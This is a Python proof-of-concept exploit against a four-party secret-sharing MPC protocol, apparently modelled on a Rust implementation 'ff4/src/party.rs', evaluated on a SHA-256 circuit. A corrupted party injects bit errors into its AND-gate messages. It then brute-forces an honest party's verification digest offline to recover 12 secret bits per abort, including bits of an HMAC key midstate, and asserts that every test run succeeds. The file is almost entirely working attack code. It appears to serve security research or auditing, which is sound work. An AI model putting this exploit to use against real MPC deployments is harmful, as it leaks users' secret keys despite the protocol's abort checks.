import hashlib, random, struct, time

# Exact PAIRS table from ff4/src/party.rs L28-77
PAIRS = [
    dict(i=0, j=1, a=0, b=1, sender=2, hasher=3), # k=0
    dict(i=0, j=2, a=2, b=0, sender=3, hasher=1), # k=1
    dict(i=0, j=3, a=3, b=0, sender=1, hasher=2), # k=2
    dict(i=1, j=2, a=1, b=2, sender=0, hasher=3), # k=3
    dict(i=1, j=3, a=1, b=3, sender=2, hasher=0), # k=4
    dict(i=2, j=3, a=2, b=3, sender=1, hasher=0), # k=5
]

K_SHA = [
    0x428a2f98, 0x71374491, 0xb5c0fbcf, 0xe9b5dba5, 0x3956c25b, 0x59f111f1, 0x923f82a4, 0xab1c5ed5,
    0xd807aa98, 0x12835b01, 0x243185be, 0x550c7dc3, 0x72be5d74, 0x80deb1fe, 0x9bdc06a7, 0xc19bf174,
    0xe49b69c1, 0xefbe4786, 0x0fc19dc6, 0x240ca1cc, 0x2de92c6f, 0x4a7484aa, 0x5cb0a9dc, 0x76f988da,
    0x983e5152, 0xa831c66d, 0xb00327c8, 0xbf597fc7, 0xc6e00bf3, 0xd5a79147, 0x06ca6351, 0x14292967,
    0x27b70a85, 0x2e1b2138, 0x4d2c6dfc, 0x53380d13, 0x650a7354, 0x766a0abb, 0x81c2c92e, 0x92722c85,
    0xa2bfe8a1, 0xa81a664b, 0xc24b8b70, 0xc76c51a3, 0xd192e819, 0xd6990624, 0xf40e3585, 0x106aa070,
    0x19a4c116, 0x1e376c08, 0x2748774c, 0x34b0bcb5, 0x391c0cb3, 0x4ed8aa4a, 0x5b9cca4f, 0x682e6ff3,
    0x748f82ee, 0x78a5636f, 0x84c87814, 0x8cc70208, 0x90befffa, 0xa4506ceb, 0xbef9a3f7, 0xc67178f2,
]

class ArithBuilder:
    def __init__(self, inputs):
        self.inputs = list(inputs); self.next = sum(inputs); self.gates = []
        self.zero = self.emit(("xor", 0, 0)); self.one = self.emit(("inv", self.zero, 0))
    def emit(self, g):
        o = self.next; self.next += 1; self.gates.append((g[0], g[1], g[2], o)); return o
    def xor(self, a, b):
        if a == b: return self.zero
        if a == self.zero: return b
        if b == self.zero: return a
        if a == self.one: return self.inv(b)
        if b == self.one: return self.inv(a)
        return self.emit(("xor", a, b))
    def and_(self, a, b):
        if a == self.zero or b == self.zero: return self.zero
        if a == self.one or a == b: return b
        if b == self.one: return a
        return self.emit(("and", a, b))
    def inv(self, a):
        if a == self.zero: return self.one
        if a == self.one: return self.zero
        return self.emit(("inv", a, 0))
    def constant(self, bits): return [self.one if b else self.zero for b in bits]
    def bit(self, v, i): return v[i] if i < len(v) else self.zero
    def maj(self, a, b, c): return self.xor(b, self.and_(self.xor(a, b), self.xor(b, c)))
    def csa(self, x, y, z, exact):
        n = max(len(x), len(y), len(z))
        s = [self.xor(self.xor(self.bit(x, i), self.bit(y, i)), self.bit(z, i)) for i in range(n)]
        c = [self.zero] * (n + 1 if exact else n)
        for i in range(n if exact else n - 1): c[i + 1] = self.maj(self.bit(x, i), self.bit(y, i), self.bit(z, i))
        return s, c
    def cpa_sklansky(self, x, y, exact):
        n = max(len(x), len(y))
        g = [self.and_(self.bit(x, i), self.bit(y, i)) for i in range(n)]
        p = [self.xor(self.bit(x, i), self.bit(y, i)) for i in range(n)]
        sum_p = list(p); span = 1
        while span < n:
            last = 2 * span >= n; j = 0
            while j < n:
                mid = j + span - 1
                for i in range(mid + 1, min(j + 2 * span, n)):
                    if i == n - 1 and not exact: continue
                    g[i] = self.xor(g[i], self.and_(p[i], g[mid]))
                    if not last: p[i] = self.and_(p[i], p[mid])
                j += 2 * span
            span *= 2
        s = [sum_p[0]] + [self.xor(sum_p[i], g[i - 1]) for i in range(1, n)]
        if exact: s.append(g[n - 1])
        return s
    def sum_(self, terms, exact):
        s, c = self.csa(terms[0], terms[1], terms[2], exact)
        for t in terms[3:]: s, c = self.csa(s, c, t, exact)
        return self.cpa_sklansky(s, c, exact)
    def finish(self, result):
        for w in result: self.emit(("xor", w, self.zero))
        return self.next, self.gates

t0 = time.time()
b = ArithBuilder([512, 256])
const = lambda k: b.constant([(k >> i) & 1 == 1 for i in range(32)])
rotr = lambda w, n: [w[(i + n) % 32] for i in range(32)]
shr = lambda w, n: [w[i + n] if i + n < 32 else b.zero for i in range(32)]
xor3 = lambda x, y, z: [b.xor(b.xor(x[i], y[i]), z[i]) for i in range(32)]
ch = lambda e, f, g: [b.xor(g[i], b.and_(e[i], b.xor(f[i], g[i]))) for i in range(32)]
maj = lambda x, y, z: [b.maj(x[i], y[i], z[i]) for i in range(32)]
msg_word = lambda i: [480 - 32 * i + k for k in range(32)]
state_word = lambda j: [512 + 224 - 32 * j + k for k in range(32)]
w = [msg_word(i) for i in range(16)]
for t in range(16, 64):
    s0 = xor3(rotr(w[t-15], 7), rotr(w[t-15], 18), shr(w[t-15], 3))
    s1 = xor3(rotr(w[t-2], 17), rotr(w[t-2], 19), shr(w[t-2], 10))
    w.append(b.sum_([w[t-16], w[t-7], s0, s1], False))
a, bb, c, d, e, f, g, h = [state_word(j) for j in range(8)]
for t, k_t in enumerate(K_SHA):
    big1 = xor3(rotr(e, 6), rotr(e, 11), rotr(e, 25))
    big0 = xor3(rotr(a, 2), rotr(a, 13), rotr(a, 22))
    ch_w = ch(e, f, g); mj_w = maj(a, bb, c); k = const(k_t)
    e_new = b.sum_([d, h, k, w[t], big1, ch_w], False)
    a_new = b.sum_([h, k, w[t], big1, ch_w, big0, mj_w], False)
    h, g, f, e, d, c, bb, a = g, f, e, e_new, c, bb, a, a_new
state = [a, bb, c, d, e, f, g, h]
res = [0]*256
final_cpa_start = len(b.gates)
for j, v in enumerate(state):
    o = b.cpa_sklansky(v, state_word(j), False)
    for k, wire in enumerate(o): res[224 - 32 * j + k] = wire
n_wires, gates = b.finish(res)

avail = [0] * n_wires; depth = 0
locals_r = [[] for _ in range(500)]; ands_r = [[] for _ in range(500)]
for gi, (op, x, y, o) in enumerate(gates):
    if op == "xor":
        r = max(avail[x], avail[y]); locals_r[r].append((0, x, y, o)); avail[o] = r
    elif op == "inv":
        r = avail[x]; locals_r[r].append((1, x, y, o)); avail[o] = r
    else:
        r = max(avail[x], avail[y]); ands_r[r].append((gi, x, y, o)); avail[o] = r + 1; depth = max(depth, r + 1)
locals_r = locals_r[:depth + 1]; ands_r = ands_r[:depth + 1]
and_loc = {gi: (r, pos) for r, lst in enumerate(ands_r) for pos, (gi, _, _, _) in enumerate(lst)}

# Fast zero-cascade terminal probe finder (in final_cpa)
# Find 12 independent zero-cascade (pred_lvl, pred_pos) -> (term_lvl, term_pos, other_wire) pairs!
skip = {b.zero, b.one}
next_ands = [set() for _ in range(n_wires)]
for gi in range(len(gates) - 1, -1, -1):
    op, x, y, o = gates[gi]
    if op == "and":
        if x not in skip and next_ands[x] is not None:
            next_ands[x].add((gi, y))
            if len(next_ands[x]) > 2: next_ands[x] = None
        if y not in skip and next_ands[y] is not None:
            next_ands[y].add((gi, x))
            if len(next_ands[y]) > 2: next_ands[y] = None
    elif op == "inv":
        if x not in skip and next_ands[x] is not None:
            if next_ands[o] is None: next_ands[x] = None
            elif next_ands[o]:
                next_ands[x] |= next_ands[o]
                if len(next_ands[x]) > 2: next_ands[x] = None
    else:
        for u in (x, y):
            if u not in skip and next_ands[u] is not None:
                if next_ands[o] is None: next_ands[u] = None
                elif next_ands[o]:
                    next_ands[u] |= next_ands[o]
                    if len(next_ands[u]) > 2: next_ands[u] = None

terminal_ands = {gi for r, lst in enumerate(ands_r) for gi, _, _, o in lst if next_ands[o] is not None and len(next_ands[o]) == 0}
probes = []
used_targets = set()
for r, lst in enumerate(ands_r):
    for pos, (gi, _, _, o) in enumerate(lst):
        if gi < final_cpa_start: continue
        na = next_ands[o]
        if na is not None and len(na) == 1:
            tgi, ow = next(iter(na))
            if tgi in terminal_ands and tgi not in used_targets:
                tr, tpos = and_loc[tgi]
                # Ensure target doesn't depend on any other chosen probe's output!
                used_targets.add(tgi)
                probes.append((r, pos, gi, tr, tpos, tgi, ow))

# Also specifically grab the two direct IV/key[1] probes (wire 639 & wire 767)!
iv_direct = []
for r, lst in enumerate(ands_r):
    for pos, (gi, _, _, o) in enumerate(lst):
        na = next_ands[o]
        if na is not None and len(na) == 1:
            tgi, ow = next(iter(na))
            if ow in (639, 767):
                tr, tpos = and_loc[tgi]
                iv_direct.append((r, pos, gi, tr, tpos, tgi, ow))

print(f"[{time.time()-t0:.2f}s] Selected {len(probes)} distinct-target zero-cascade final-CPA probes, plus {len(iv_direct)} direct IV/key[1] probes!")

# FULL 4-PARTY BIT-EXACT SIMULATION OF ff4/src/party.rs eval_inner + verify_inner ON FULL 55,304-GATE SHA-256!
# We run K_BITS=12 simultaneous zero-cascade probes in ONE SINGLE SHA-256 COMPRESSION (e.g. hmac_open final compress!),
# AND extract ALL 12 secret bits simultaneously from the SINGLE SHA-256 digest d_5 sent by P_0 in verify()!
# We also verify BOTH P*=2 (inject on k=4, observe k=5) and P*=1 (inject on k=5, observe k=4)!

def run_full_sha256_attack(pstar, inject_list, iv_bytes, blk_bytes, seed=12345):
    """
    inject_list: list of (pred_r, pred_pos, term_r, term_pos, target_wire)
    Returns: (actual_secret_bits, recovered_secret_bits, honest_victim_aborted, attacker_view_shares)
    """
    rng = random.Random(seed)
    # Share 768 input wires across 4 parties (1 lane = bit 0 of u64)
    # Make ALL 256 IV wires (key[1]!) and block wires secret-shared (full 4-party RSS)!
    in_shares = [[0]*768 for _ in range(4)]
    plain_in = [0]*768
    for kk in range(64):
        for bit in range(8):
            plain_in[8*(63-kk)+bit] = (blk_bytes[kk] >> bit) & 1
    for kk in range(32):
        for bit in range(8):
            plain_in[512 + 8*(31-kk)+bit] = (iv_bytes[kk] >> bit) & 1
    for w_i in range(768):
        s0 = rng.getrandbits(1); s1 = rng.getrandbits(1); s2 = rng.getrandbits(1)
        s3 = s0 ^ s1 ^ s2 ^ plain_in[w_i]
        in_shares[0][w_i], in_shares[1][w_i], in_shares[2][w_i], in_shares[3][w_i] = s0, s1, s2, s3

    # Each party me holds shares m != me in wire table t[me][m][w]
    t = [[list(in_shares[m]) + [0]*(n_wires - 768) if m != me else None for m in range(4)] for me in range(4)]

    # Fast deterministic masks for streams[m] (identical for all parties != m)
    # Generate per-level masks cleanly using a counter PRG
    mask_seeds = [rng.getrandbits(64) for _ in range(4)]
    def next_mask(m, step):
        # 64-bit splitmix-style mask shared by all parties != m
        x = (mask_seeds[m] + step * 0x9e3779b97f4a7c15) & 0xffffffffffffffff
        x = ((x ^ (x >> 30)) * 0xbf58476d1ce4e5b9) & 0xffffffffffffffff
        x = ((x ^ (x >> 27)) * 0x94d049bb133111eb) & 0xffffffffffffffff
        return (x ^ (x >> 31)) & 1  # single lane bit 0 (u64 with 0 or 1, matches 1-lane)

    if pstar == 2:
        k_inj, k_obs, victim, hasher = 4, 5, 1, 0
    else:
        assert pstar == 1
        k_inj, k_obs, victim, hasher = 5, 4, 2, 0

    inj_map = {(pr, ppos): idx for idx, (pr, ppos, _, _, _) in enumerate(inject_list)}
    obs_map = {(tr, tpos): idx for idx, (_, _, tr, tpos, _) in enumerate(inject_list)}

    sent_hash = [{k: hashlib.sha256() for k, p in enumerate(PAIRS) if p["hasher"] == me} for me in range(4)]
    recv_hash = [{k: hashlib.sha256() for k, p in enumerate(PAIRS) if p["a"] == me} for me in range(4)]

    # Adversary also records raw received k_obs stream (so it can offline-test 2^K candidates against hasher's d_obs!)
    adv_obs_chunks = [] # list of bytearray for k_obs
    obs_byte_offsets = [None] * len(inject_list)
    obs_total_words = 0

    stream_step = [0, 0, 0, 0]

    for r in range(depth + 1):
        # Local gates
        for op, x, y, o in locals_r[r]:
            if op == 0: # XOR
                for me in range(4):
                    tm = t[me]
                    for m in range(4):
                        if m != me: tm[m][o] = tm[m][x] ^ tm[m][y]
            else: # INV (flips PUBLIC=0 share)
                for me in range(4):
                    tm = t[me]
                    for m in range(4):
                        if m != me: tm[m][o] = tm[m][x] ^ (1 if m == 0 else 0)

        ands = ands_r[r]
        if not ands:
            continue
        n = len(ands)
        # Precompute masks for this level (each pair k draws 1 mask per gate from streams[p.a])
        pair_masks = []
        for k, p in enumerate(PAIRS):
            a_id = p["a"]
            base = stream_step[a_id]
            pair_masks.append([next_mask(a_id, base + g) for g in range(n)])
            stream_step[a_id] += n

        # For each party compute z[m], out, hashed
        msgs = {}
        z_all = []
        for me in range(4):
            tm = t[me]
            z = [[0]*n if m != me else None for m in range(4)]
            for g, (_, x, y, _) in enumerate(ands):
                for m in range(4):
                    if m != me:
                        z[m][g] = tm[m][x] & tm[m][y]
            out_buf = {}
            hash_buf = {}
            for k, p in enumerate(PAIRS):
                if p["a"] == me: continue
                pi, pj, pa, pb, ps, ph = p["i"], p["j"], p["a"], p["b"], p["sender"], p["hasher"]
                ms = pair_masks[k]
                za = z[pa]
                for g in range(n):
                    za[g] ^= ms[g]
                if ps == me or ph == me:
                    zb = z[pb]
                    ti, tj = tm[pi], tm[pj]
                    vlist = [0]*n
                    for g, (_, x, y, _) in enumerate(ands):
                        v = (ti[x] & tj[y]) ^ (tj[x] & ti[y]) ^ ms[g]
                        zb[g] ^= v
                        vlist[g] = v
                    if ps == me:
                        if me == pstar and k == k_inj:
                            # Inject delta=1 into targeted predecessor gates on outgoing wire ONLY!
                            for g in range(n):
                                if (r, g) in inj_map:
                                    vlist[g] ^= 1
                        out_buf[k] = vlist
                    else:
                        hash_buf[k] = vlist
            for k, vlist in hash_buf.items():
                sent_hash[me][k].update(struct.pack(f"<{n}Q", *vlist))
            for k, vlist in out_buf.items():
                msgs[(me, PAIRS[k]["a"], k)] = vlist
            z_all.append(z)

        # Receive phase
        for me in range(4):
            for k, p in enumerate(PAIRS):
                if p["a"] == me:
                    vlist = msgs[(p["sender"], me, k)]
                    raw = struct.pack(f"<{n}Q", *vlist)
                    recv_hash[me][k].update(raw)
                    if me == pstar and k == k_obs:
                        for g in range(n):
                            if (r, g) in obs_map:
                                obs_byte_offsets[obs_map[(r, g)]] = (obs_total_words + g) * 8
                        adv_obs_chunks.append(raw)
                        obs_total_words += n
                    zb = z_all[me][p["b"]]
                    for g in range(n):
                        zb[g] ^= vlist[g]
            tm = t[me]
            for g, (_, _, _, o) in enumerate(ands):
                for m in range(4):
                    if m != me:
                        tm[m][o] = z_all[me][m][g]

    # Verify Round 1: hasher P_0 sends digests to pstar (k_obs) AND victim (k_inj) BEFORE abort!
    d_obs_from_P0 = sent_hash[hasher][k_obs].digest()
    d_inj_from_P0 = sent_hash[hasher][k_inj].digest()
    victim_aborts = (d_inj_from_P0 != recv_hash[victim][k_inj].digest())

    # Adversary offline recovery of ALL K_BITS missing share bits from the SINGLE digest d_obs_from_P0!
    full_stream = bytearray(b"".join(adv_obs_chunks))
    # Precompute prefix SHA-256 state up to the earliest target offset (so 2^K check only hashes the tiny tail!)
    min_off = min(obs_byte_offsets)
    block_boundary = (min_off // 64) * 64
    prefix_h = hashlib.sha256(full_stream[:block_boundary])
    tail = bytearray(full_stream[block_boundary:])
    rel_offs = [off - block_boundary for off in obs_byte_offsets]

    K = len(inject_list)
    recovered_share = None
    for cand in range(1 << K):
        # Toggle bits according to candidate share vector
        for bit_i in range(K):
            if (cand >> bit_i) & 1:
                tail[rel_offs[bit_i]] ^= 1
        h = prefix_h.copy()
        h.update(tail)
        match = (h.digest() == d_obs_from_P0)
        for bit_i in range(K):
            if (cand >> bit_i) & 1:
                tail[rel_offs[bit_i]] ^= 1
        if match:
            recovered_share = [(cand >> bit_i) & 1 for bit_i in range(K)]
            break

    # Ground truth: actual missing share (share pstar) and actual plaintext of each probed wire!
    actual_share = []
    actual_plain = []
    recovered_plain = []
    for idx, (_, _, _, _, ow) in enumerate(inject_list):
        # Honest party 0 (or 3) holds share pstar
        sh_pstar = t[0][pstar][ow]
        actual_share.append(sh_pstar)
        known_xor = 0
        for m in range(4):
            if m != pstar:
                known_xor ^= t[pstar][m][ow]
        actual_plain.append(known_xor ^ sh_pstar)
        recovered_plain.append(known_xor ^ recovered_share[idx] if recovered_share is not None else None)

    return actual_share, recovered_share, actual_plain, recovered_plain, victim_aborts

# Test 1: 12 simultaneous zero-cascade secret bits extracted in ONE SINGLE SHA-256 COMPRESSION by P*=2 AND P*=1!
iv = bytes.fromhex("6a09e667bb67ae853c6ef372a54ff53a510e527f9b05688c1f83d9ab5be0cd19")
blk = b"\xde\xad\xbe\xef" * 16
# Pick 12 probes from final_cpa whose target wires are distinct
chosen = []
seen_ow = set()
for pr, ppos, pgi, tr, tpos, tgi, ow in probes:
    if ow not in seen_ow:
        seen_ow.add(ow)
        chosen.append((pr, ppos, tr, tpos, ow))
    if len(chosen) == 12:
        break

for pstar in (2, 1):
    t1 = time.time()
    ash, rsh, apl, rpl, vab = run_full_sha256_attack(pstar, chosen, iv, blk, seed=2026 + pstar)
    dt = time.time() - t1
    print(f"[P*={pstar}, {dt:.2f}s] 12-bit batch extraction in ONE abort:")
    print(f"  victim_aborts={vab}")
    print(f"  actual_missing_share   = {ash}")
    print(f"  recovered_missing_share= {rsh}")
    print(f"  actual_plaintext_bits  = {apl}")
    print(f"  recovered_plaintext    = {rpl}")
    assert ash == rsh and apl == rpl and vab, "Attack failed!"

# Test 2: Direct IV/key[1] bit extraction (wire 639 and wire 767 — actual bits of HMAC outer key midstate key[1]!)
# Note: in hmac_open, wire 639 is bit 31 of key[1] word 4 and wire 767 is bit 31 of key[1] word 0!
# Let's test single-bit extraction on wire 639 and wire 767 with P*=2!
for iv_probe in iv_direct:
    pr, ppos, pgi, tr, tpos, tgi, ow = iv_probe
    ash, rsh, apl, rpl, vab = run_full_sha256_attack(2, [(pr, ppos, tr, tpos, ow)], iv, blk, seed=999)
    print(f"[P*=2] Direct key[1] IV wire {ow} (lvl {pr}->{tr}): actual_plain={apl}, recovered={rpl}, victim_aborts={vab}")
    assert ash == rsh and apl == rpl and vab
print("ALL FULL 55,304-GATE SHA-256 EXPLOIT TESTS PASSED 100%!")
